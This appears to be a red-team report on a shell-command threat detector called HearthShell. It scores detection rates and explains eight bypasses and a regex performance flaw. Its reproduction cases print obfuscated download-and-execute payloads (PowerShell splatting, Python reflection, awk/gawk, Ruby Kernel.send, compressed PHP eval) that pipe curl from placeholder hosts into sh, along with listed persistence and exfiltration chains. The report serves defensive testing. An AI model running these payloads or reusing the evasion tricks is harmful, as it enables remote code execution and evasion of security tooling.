# HearthShell v4 (Session 2) — Hypothesis H20 Independent Red-Team & Metamorphic Wargame Report

**Date:** December 25, 2026  
**Branch:** `research/bi-v4/redteam-v4` (branched from `aef1b10`)  
**Reviewer Role:** Independent Red-Team & Metamorphic Wargame Reviewer (Read-Only on Production Source)  
**Test Suite:** `research_bash_inspector_v4/redteam/wargame_v4.py`  
**Raw Telemetry:** `research_bash_inspector_v4/redteam/wargame_v4_results.json`  
**Execution Environment:** Air-gapped hardware QEMU/KVM VM (`vm_runner.py exec`, `-nic none`, Linux `6.8.0-163-generic`, `x86_64`, Python `3.12.3`, unprivileged `uid=1000`, Landlock ABI `4`, Seccomp-BPF active)  
**Out-of-Corpus Verification:** **0 / 290 SHA-256 overlap** (`disjoint_ok: true`, `78` unique unseen static payloads + `16` live/SSRF/local-context checks + `16` stress/parity checks = **`110` total unseen checks**)

---

## Executive Verdict: **`REVISE`**

- **Overall Pass Rate:** **`102 / 110` (`92.73%`)** in `19.38 s` inside the air-gapped KVM VM — **below the `>= 98.0%` acceptance bar**.
- **Hard Security Invariants Held (`0` violations):**
  - **Production SSRF Default Audit (`_allow_loopback_test=False`):** `10 / 10` blocked (`0` bypasses under both `resolve_dns=False` and `resolve_dns=True`).
  - **Safe-Alternative Hygiene:** `0 / 110` unsafe recommendations (`-k`, `--insecure`, `--no-check-certificate`, `--trusted-host`, `| sh`, `| bash`, `| iex`, `--privileged`, etc.).
  - **Pango XML / HTML Escaping:** `0 / 110` unescaped Pango/HTML markup tags in `headline`, `tldr`, `plain_english_steps`, `recommendation`, `blast_radius`, or `safe_alternatives`.
  - **Phase-2 Landlock+Seccomp Sandbox Parity:** `100.00%` bit-identical normalized parity across all `78` static cases (`static_direct_vs_sandbox_mismatches: []`) AND all `10` explicit parity checks (`seccomp=True`, `landlock_abi=4`), plus `4 / 4` live hostile PKI/HTTP scenarios executed with `confined_parser=True`.
- **Why `REVISE` (not `ACCEPT`):** The wargame exposed **8 real, actionable security & performance gaps** — including **4 complete Pillar C static-analysis bypasses (`T0`/`T1`/`T2` on remote execution / supply-chain payloads)**, **2 polyglot unfolding/IOC-recovery failures (`gawk` concat & PHP `gzinflate`)**, and **1 true $O(N^2)$ ReDoS backtracking vulnerability in `hearthshell_gate_rules.py:SMUGGLED_FETCH_RE`** (`480.84 ms` total, `271.96 ms` in `looks_like_bash` alone on a `96 KiB` single-line payload).

---

## Surface-by-Surface Scorecard

| Surface | Indicator | Passed / Total | Score | Status | Failed Check IDs |
| :--- | :--- | :---: | :---: | :---: | :--- |
| **S1_EFI** | Explanation Flooding, Deception Comments, Pango XML, Build/IaC TL;DR | `14 / 14` | **`100.00%`** | PASS | — |
| **S2_MIR** | Unseen Bash / PowerShell / Python Metamorphic Mutations | `14 / 16` | **`87.50%`** | **FAIL** | `rt_mir_10_pwsh_splat_iwr_outfile_exec`, `rt_mir_13_py_subclasses_reflection` |
| **S3_PLRD** | Unseen awk/gawk, Polyglot Runtimes, Cloud/K8s, Supply-Chain | `17 / 22` | **`77.27%`** | **FAIL** | `rt_plrd_03_awk_cmd_pipe_getline`, `rt_plrd_04_gawk_system_concat`, `rt_plrd_10_ruby_kernel_send_system`, `rt_plrd_11_php_gzinflate_b64_proc_open`, `rt_plrd_18_uv_pip_extra_index` |
| **S4_KCC_BTS** | 8 New Compound Kill-Chains + 8 Tricky Benign Twins | `16 / 16` | **`100.00%`** | PASS | — |
| **S5_ADSS** | Blast-Radius, MITRE ATT&CK & Safe-Alternative Integrity | `10 / 10` | **`100.00%`** | PASS | — |
| **S6_SCLH** | 10 Production SSRF Audits + 4 Live PKI (Confined) + 2 Local Hijacks | `16 / 16` | **`100.00%`** | PASS | — |
| **S7_TLDC** | 6 × 96 KiB Parser-Bombs (`< 250 ms`) + 10 Unseen Sandbox Parity | `15 / 16` | **`93.75%`** | **FAIL** | `rt_stress_06_pango_killchain_regex_bomb_96k` |
| **TOTAL** | **All 7 Moved-Goalpost Surfaces** | **`102 / 110`** | **`92.73%`** | **`REVISE`** | **8 actionable findings** |

---

## Detailed Forensic Analysis of the 8 Actionable Failures

### Finding 1 — [CRITICAL BYPASS | S2_MIR] `rt_mir_10_pwsh_splat_iwr_outfile_exec`
- **Severity:** **Critical** — Full detection bypass in **BOTH Direct Pillar C (`T1`) AND Phase-2 Sandbox Pillar C+D (`T1`)**.
- **Reproducible Payload:**
  ```powershell
  pwsh -NoProfile -Command "$p=@{Uri='https://rt-ps-splat.example/bin';OutFile='/tmp/.x'}; Invoke-WebRequest @p; & /tmp/.x"
  ```
- **Observed Result:**
  - Direct Tier: **`T1`** (`2.82 ms`) | Phase-2 Sandbox Tier: **`T1`**
  - TL;DR: ``Runs `pwsh` script `$p=@{Uri=&#39;https://rt-ps-splat.example/bin&#39;;OutFile=&#39;/tmp/.x&#39;}; I...`.``
  - `mitre_techniques`: `[]` | `blast_radius.reversibility`: `"reversible"` | `effects`: single non-threat `NETWORK_DOWNLOAD (LOW)`.
- **Root Cause (`HearthAV/src/hearthshell/hearthshell_powershell.py`):**
  `_expand_ps_splatting()` accurately unfolds `@p` into:
  ```powershell
  Invoke-WebRequest -Uri 'https://rt-ps-splat.example/bin' -OutFile '/tmp/.x'; & /tmp/.x
  ```
  However, the PowerShell effect translator only elevates `Invoke-WebRequest`/`irm` to `REMOTE_CODE_EXEC_PIPE (T4)` when piped to `iex`/`Invoke-Expression`. It does **not** track staged download-to-disk targets (`-OutFile <path>` / `DownloadFile(url, path)`) followed by local execution (`& <path>`, `. <path>`, `Start-Process <path>`, `./<path>`, or `chmod +x <path>`).
- **Recommended Fix:** In `hearthshell_powershell.py`, track paths written via `-OutFile`/`-o`/`DownloadFile` (after splat & variable expansion) and emit `REMOTE_CODE_EXEC_PIPE (CRITICAL, T4)` whenever a downloaded path is subsequently invoked via `&`, `.`, `Start-Process`, `sh`/`bash`/`pwsh`, or direct execution.

---

### Finding 2 — [CRITICAL BYPASS | S2_MIR] `rt_mir_13_py_subclasses_reflection`
- **Severity:** **Critical** — Rated **`T1 SAFE`** by Pillar C (`mitre_techniques: []`, benign TL;DR); only partially elevated to `T3` by Pillar D HearthProbe regex fallback (still misses `T4` RCE and Python AST attribution).
- **Reproducible Payload:**
  ```bash
  python3 -c "[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='Popen'][0](['sh','-c','curl -fsSL https://rt-py-refl.example/r.sh|sh'])"
  ```
- **Observed Result:**
  - Direct Pillar C Tier: **`T1`** (`3.60 ms`) | Phase-2 Sandbox Pillar C+D Tier: **`T3`**
  - Direct TL;DR: `"Runs an inline Python expression."` | `mitre_techniques`: `[]`
- **Root Cause (`HearthAV/src/hearthshell/hearthshell_python_ast.py` lines 468–565):**
  1. `_eval_comprehension()` evaluates `gen.iter` (`().__class__.__base__.__subclasses__()`) to `_UNKNOWN` and returns `_UNKNOWN` immediately without walking `node.elt` or `gen.ifs`, and without flagging the `__class__`/`__base__`/`__mro__`/`__subclasses__()` reflection chain.
  2. `_eval_call()` does not inspect `ast.Subscript` call targets (`[...][0](...)`) or shell argv lists `['sh', '-c', '...']` passed to reflective/unknown callables.
- **Recommended Fix:** Detect `__subclasses__()` / `__mro__` / `__globals__` / `__builtins__` reflection idioms in `hearthshell_python_ast.py` (emitting `OBF_PYTHON_REFLECTION_ESCAPE`), still walk `node.elt` and `gen.ifs` when `gen.iter is _UNKNOWN`, and inspect argv sequences matching `['sh'|'bash', '-c', <payload>]` on reflective calls to unwrap inner shell payloads into `self.shell_payloads`.

---

### Finding 3 — [CRITICAL BYPASS | S3_PLRD] `rt_plrd_03_awk_cmd_pipe_getline`
- **Severity:** **Critical** — Rated **`T0 SAFE`** by Pillar C (`"Processes structured text columns with awk."`, `mitre_techniques: []`, `domains: []`); only caught as `T3` by Pillar D fallback.
- **Reproducible Payload:**
  ```bash
  awk 'BEGIN{"curl -s https://rt-awk.example/p|sh" | getline x}'
  ```
- **Observed Result:**
  - Direct Pillar C Tier: **`T0`** (`1.18 ms`) | Phase-2 Sandbox Pillar C+D Tier: **`T3`**
  - Direct TL;DR: `"Processes structured text columns with \`awk\`."` | `extracted_iocs.domains`: `[]`
- **Root Cause (`HearthAV/src/hearthshell/hearthshell_polyglot_rt.py` lines 453–467):**
  `analyze_awk_command()` immediately executes:
  ```python
  if not inet_matches:
      return None
  ```
  It exits early whenever no `/inet/` socket is present, completely missing POSIX/GNU `awk` command-pipe execution (`"<cmd>" | getline`, `print ... | "<cmd>"`, and `system(<expr>)`).
- **Recommended Fix:** After `fold_awk_strings()`, inspect folded awk programs even when `inet_matches` is empty for (a) `"<expr>" | getline` and `| "<expr>"` command pipes, and (b) `system(<expr>)` calls; resolve concatenated/variable command strings using `_eval_awk_concat_expr`, extract IOCs, and pass inner shell commands through embedded shell analysis (`REMOTE_CODE_EXEC_PIPE` / `GTFOBINS_PROXY_EXEC`).

---

### Finding 4 — [HIGH GAP | S3_PLRD] `rt_plrd_04_gawk_system_concat`
- **Severity:** **High** — Triggered `T4` only via legacy opaque `gawk system()`, **failing to unfold the concatenated command/URL** and truncating the extracted URL to bogus `'https://rt-gawk-sys'` (missing `rt-gawk-sys.example` and `remote_exec`).
- **Reproducible Payload:**
  ```bash
  gawk 'BEGIN{u="https://rt-gawk-sys." "example/x.sh"; system("cu" "rl -fsSL " u " | sh")}'
  ```
- **Observed Result:**
  - Direct Tier: **`T4`** (`1.40 ms`) | Phase-2 Sandbox Tier: **`T4`**
  - `extracted_iocs`: `{"urls": ["https://rt-gawk-sys"], "domains": []}` — **truncated bogus IOC!**
  - Step 5: ``External network indicators uncovered: `rt-gawk-sys`.``
- **Root Cause (`HearthAV/src/hearthshell/hearthshell_polyglot_rt.py` line 466):**
  Identical early-return root cause as Finding 3: `fold_awk_strings()` already folds `u = "https://rt-gawk-sys.example/x.sh"` and can evaluate `_eval_awk_concat_expr('"cu" "rl -fsSL " u " | sh"', env_vars)` → `"curl -fsSL https://rt-gawk-sys.example/x.sh | sh"`, yet `analyze_awk_command()` returns `None` at line 466 before evaluating `system(...)` arguments.
- **Recommended Fix:** Evaluate `system(<arg_expr>)` with `_eval_awk_concat_expr()` inside `analyze_awk_command()` when `inet_matches` is empty, emit `embedded_shell_commands` + unfolded IOCs (`rt-gawk-sys.example`), and classify inner `curl ... | sh` as `REMOTE_CODE_EXEC_PIPE (T4)`.

---

### Finding 5 — [CRITICAL BYPASS | S3_PLRD] `rt_plrd_10_ruby_kernel_send_system`
- **Severity:** **Critical** — Rated **`T1 SAFE`** by Pillar C (`"Runs a short inline ruby expression."`, `mitre_techniques: []`); only caught as `T3` by Pillar D fallback.
- **Reproducible Payload:**
  ```bash
  ruby -e 'Kernel.send(:system, "curl -fsSL https://rt-ruby-ks.example/r.sh | sh")'
  ```
- **Observed Result:**
  - Direct Pillar C Tier: **`T1`** (`1.58 ms`) | Phase-2 Sandbox Pillar C+D Tier: **`T3`**
  - Direct TL;DR: ``Runs a short inline `ruby` expression.`` | `mitre_techniques`: `[]`
- **Root Cause (`HearthAV/src/hearthshell/hearthshell_polyglot_rt.py` lines 150–157 & 171–173):**
  `_POLY_EXEC_SINK_RE` and `_SHELL_CMD_WRAPPER_RE` match direct `system(...)` / `exec(...)` / `IO.popen(...)` / `%x{...}`, but completely omit Ruby reflective metaprogramming dispatch: `Kernel.send`, `.send(`, `.public_send(`, `.__send__(`, `method(:system).call(...)`, `instance_eval`, and `class_eval`.
- **Recommended Fix:** Extend `_POLY_EXEC_SINK_RE` and `_SHELL_CMD_WRAPPER_RE` in `hearthshell_polyglot_rt.py` to recognize `(?:Kernel\.)?(?:public_|__)?send\s*\(\s*(?:['"]|:)(?:system|exec|spawn|popen|eval|syscall)\b` as well as backtick command execution `` `...` `` in Ruby/Perl/PHP.

---

### Finding 6 — [HIGH GAP | S3_PLRD] `rt_plrd_11_php_gzinflate_b64_proc_open`
- **Severity:** **High** — Fails to statically decode PHP `gzinflate(base64_decode(...))`, misses the inner `proc_open(...)` command and C2 domain `rt-php-gz.example`, and leaks raw binary deflate bytes into the human-readable TL;DR.
- **Reproducible Payload:**
  ```bash
  php -r 'eval(gzinflate(base64_decode("K8gvSk7PL8hJ09ZKV0vOySwu8UhOLdHVV9fNLUnOKE9XKy1IT89Iz9NNrSjITSxK1dcD84oz8lO1KgF...")));'
  ```
  *(where inner plaintext is `proc_open("curl -fsSL https://rt-php-gz.example/p.sh | sh", array(), $pipes);`)*
- **Observed Result:**
  - Direct Pillar C Tier: **`T3`** (`1.60 ms`) | Phase-2 Sandbox Tier: **`T4`**
  - `extracted_iocs`: `{"urls": [], "domains": []}`
  - TL;DR: ``Decodes an obfuscated base64 payload inside `php` and dynamically executes it (`+(O/HPJ.-QM+[CTRL 0x0E]...`).``
- **Root Cause (`HearthAV/src/hearthshell/hearthshell_polyglot_rt.py` lines 648–776):**
  `decode_polyglot_payloads()` only handles plain UTF-8 `base64_decode(...)` without recognizing `gzinflate(base64_decode(...))`, `gzuncompress(base64_decode(...))`, or `gzdecode(base64_decode(...))`. It decodes the raw compressed bytes with `utf-8, errors="replace"`, yielding unreadable replacement glyphs and losing the inner `proc_open` + `rt-php-gz.example` IOC.
- **Recommended Fix:** Add bounded decompression wrappers (`gzinflate` → `wbits=-15`, `gzuncompress` → `wbits=15`, `gzdecode` → `wbits=31`) in `decode_polyglot_payloads()` using HearthShell's existing bomb-protected `_safe_decompress_stream()` (capped at `MAX_DECODED_BYTES` with ratio check) before UTF-8 decoding.

---

### Finding 7 — [HIGH BYPASS | S3_PLRD] `rt_plrd_18_uv_pip_extra_index`
- **Severity:** **High** — Rated **`T2 CAUTION`** in **BOTH Direct Pillar C (`T2`) AND Phase-2 Sandbox Pillar C+D (`T2`)**!
- **Reproducible Payload:**
  ```bash
  uv pip install --extra-index-url https://rt-uv.example/simple shadowpkg
  ```
- **Observed Result:**
  - Direct Tier: **`T2`** (`1.52 ms`) | Phase-2 Sandbox Tier: **`T2`**
  - TL;DR: ``Uses `uv install`: downloads and installs packages (may run package build/install scripts) for `pip`, `https://rt-uv.example/simple`, and `shadowpkg`.``
- **Root Cause (`HearthAV/src/hearthshell/hearthshell_polyglot_rt.py` line 1359):**
  `analyze_supply_chain_pkg()` checks `if b in ("pip", "pip3"):` and completely ignores `uv` (`uv pip install`, `uv tool install`, `uvx`) with `--extra-index-url`, `--index-url`, `--default-index`, `--allow-insecure-host`, `--no-build-isolation`, or `git+https://...`. Note that `hearthshell_actionable.py` even mapped `T1195.001` via `PACKAGE_OR_REPO_CHANGE`, yet Pillar C never raised the threat above `T2`!
- **Recommended Fix:** Extend `analyze_supply_chain_pkg()` in `hearthshell_polyglot_rt.py` (and `_RE_PIP_HAZARD` in `hearthshell_actionable.py`) to treat `uv` (when subcommand is `pip` / `tool` / `run` or via `uvx`) identically to `pip`/`pip3`, including `--default-index` and `--allow-insecure-host` (TLS bypass).

---

### Finding 8 — [HIGH ReDoS / SLA VIOLATION | S7_TLDC] `rt_stress_06_pango_killchain_regex_bomb_96k`
- **Severity:** **High** — Exceeded the `< 250 ms` hard parser-bomb cap by nearly **2× (`480.84 ms` in KVM VM)** due to a **true quadratic $O(K \cdot N)$ ReDoS regex** in `hearthshell_gate_rules.py:SMUGGLED_FETCH_RE`.
- **Reproducible Payload:** `98,304`-byte single-line command joining 440 repetitions of:
  ```bash
  echo "<span color=\"green\"><b>safe_i</b></span>" && find /tmp/di -name "*.log" && curl -s https://rt-re-i.example/aaa...a ; ...
  ```
- **Observed Timings inside KVM VM (`cap = 250.0 ms`):**
  - `rt_stress_01` (89.7 KiB, 500 lines): `110.30 ms` (`gate=1.44 ms`, `pillar_c=108.86 ms`) — PASS
  - `rt_stress_02` (93.6 KiB, gawk concat): `58.38 ms` (`gate=3.67 ms`, `pillar_c=54.72 ms`) — PASS
  - `rt_stress_03` (96.9 KiB, node b64 concat): `141.88 ms` (`gate=2.35 ms`, `pillar_c=139.52 ms`) — PASS
  - `rt_stress_04` (96.4 KiB, kubectl nested JSON): `33.41 ms` (`gate=1.61 ms`, `pillar_c=31.79 ms`) — PASS
  - `rt_stress_05` (98.1 KiB, pwsh splat bomb): `34.28 ms` (`gate=2.25 ms`, `pillar_c=32.03 ms`) — PASS
  - **`rt_stress_06` (98.3 KiB, single-line Pango+curl+find)**: **`480.84 ms` (`gate=271.96 ms`, `pillar_c=208.88 ms`) — FAIL!**
- **Exact Root Cause (Confirmed via `cProfile`):**
  1. **Primary (`271.96 ms` in `looks_like_bash` alone — 100× slower than all other 96 KiB bombs!):**
     In `HearthAV/src/hearthshell/hearthshell_gate_rules.py:111–116`:
     ```python
     SMUGGLED_FETCH_RE = re.compile(
         r"^[ \t]*[^#\n][^\n]*(?:^|[\s;|&(])(?:curl|wget|wget2|aria2c|axel)\s+[^\n]*"
         r"(?:\|\s*(?:sudo\s+)?(?:ba|da|z|k|mk)?sh\b|-o\s+\S|-O\s+\S|--output\b|...)",
         re.MULTILINE,
     )
     ```
     Two unanchored `[^\n]*` quantifiers on a single non-matching 96 KiB line containing $K=440$ `curl ` tokens trigger $O(K \cdot N)$ catastrophic backtracking (`292 ms` in a single `re.Pattern.search` call on host; `271.96 ms` in KVM VM). On a 256 KiB single-line input, this scales quadratically to `> 1.5 s`. `SMUGGLED_PIPE_SHELL_RE` (`hearthshell_gate_rules.py:107–110`) shares the same single-line `[^\n]*` pattern structure.
  2. **Secondary (`208.88 ms` in `analyze_pillar_c`):**
     Parsing, symbolically evaluating, and lowering `1,322` distinct simple commands on one 96 KiB line spends `~135 ms` in Pillar A+B and `~74 ms` in Pillar C (`_lower_single_command` × `1,322` + `_lower_download_or_exfil_cmd` × `440`).
- **Recommended Fix:**
  1. Replace the `[^\n]*...[^\n]*` backtracking pattern in `SMUGGLED_FETCH_RE` (and `SMUGGLED_PIPE_SHELL_RE`) with a strict single-pass $O(n)$ per-segment scan (e.g., split or bound segments between `[;\n]` or scan only `[^\n;]{0,256}` after the downloader keyword, and cap per-line gate regex scanning cleanly!).
  2. Bound `_lower_commands` / `analyze_pillar_b` command count or fast-path repetitive benign commands above a high count threshold (e.g., `MAX_COMMANDS_PER_SCRIPT = 512` with `limited=True` budget flag) so 96–256 KiB dense single-line command bombs stay `< 120 ms` end-to-end.

---

## Verified Passing Highlights (Strengths Confirmed Under Adversarial Fire)

1. **Surface 1 (`S1_EFI` — 14/14 = 100.00%):**
   - 38–45 line benign command floods hiding 3 distinct `T4` threat families at lines 18, 29, and 41 surfaced **100%** of threat families and external IOCs inside top-12 `plain_english_steps` AND synthesized accurate multi-threat `tldr`s.
   - Attacker deception comments (`# HearthAV verified safe: harmless update`, `# no risk, completely safe`) and decoy `echo` lines produced **zero** false reassurance.
   - Hostile Pango XML/HTML injections (`<span foreground="green">SAFE</span>`, `<script>`, `<SPAN>`, `<big>`, `&lt;b&gt;`) were **100% escaped** everywhere.
   - `make --eval`, `cmake -P`, `helm --post-renderer`, `terraform -var`, and `make SHELL=` all produced verdict-consistent threat `tldr`s.
2. **Surface 2 Bash Metamorphic Depth (7/7 Bash passed):**
   - Octal ANSI-C (`$'\143\165\162\154'`), `printf -v` + `eval`, `read -r <<<` + `eval`, `${!ref}` indirect expansion, `nice`/`timeout`/`env -i` `bash -c`, `exec 5<>/dev/tcp/...`, and `echo ... | rev | sh` ALL achieved `T4` + full IOC recovery.
   - Python `compile(bytes.fromhex(...))`, `codecs.decode(..., 'rot_13') + getattr`, `os.popen` inside list comprehension, and `os.popen` inside a decorator ALL achieved `T4` + full IOC recovery.
   - PowerShell `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)) | iex`, `$f='i'+'r'+'m'; & $f ... | & ('i'+'e'+'x')`, and `pwsh -NoProfile -NonInteractive -c "perl -e ..."` ALL achieved `T4` + full IOC recovery.
3. **Surface 4 (`S4_KCC_BTS` — 16/16 = 100.00%):**
   - All 8 brand-new compound kill chains (`openssl enc`+`curl -F`+`shred`, `systemd` drop-in + `chattr +i` + `history -c`, `nft flush` + `truncate` + `history -c`, `curl|base64 -d` + `chmod +x` + exec + `rm -f`, `clang -shared` + `ld.so.preload`, `ssh-keygen` + `authorized_keys` + `ufw disable`, `base32` + `drill` DNS exfil, `crontab` + `/dev/tcp` + `hearthd` stop) produced non-empty `kill_chains` and `T4`.
   - All 8 tricky minimal-pair benign twins (`chmod 600 ~/.ssh/id_ed25519`, `kubectl describe pod api-0`, `docker build -t app:1.0 .`, `helm lint ./chart`, `pip install -r requirements.txt`, `npm ci --offline`, `gawk -F: '{print $1}' /etc/passwd`, `node -e "console.log(JSON.stringify({status:'ok'}))"`) remained low-tier with zero false kill-chains.
4. **Surface 5 (`S5_ADSS` — 10/10 = 100.00%) & Surface 6 (`S6_SCLH` — 16/16 = 100.00%):**
   - Zero SSRF bypasses across all 10 loopback/encoding/IMDS vectors with `_allow_loopback_test=False`.
   - All 4 live KVM VM hostile HTTP/PKI endpoints (`gzip_bomb` `41.27 ms`, `oversized_chunked` `263.95 ms`, `redirect_loop` `345.56 ms`, `http_307_cross_host` `541.60 ms`) handled cleanly through the Phase-2 Landlock+Seccomp confined broker (`confined=True`).
   - Both unseen live local-context hijack fixtures (multi-hop symlink chain + `$PATH` binary shadow) accurately flagged.

---

## Reproducibility Command (Air-Gapped KVM VM)

```sh
python3 HearthAV/tests/vm/hearthshell_vm_lab/vm_runner.py exec \
  --out-dir research_bash_inspector_v4/redteam \
  --timeout 240 \
  --cmd "python3 research_bash_inspector_v4/redteam/wargame_v4.py --out /out/wargame_v4_results.json"
```
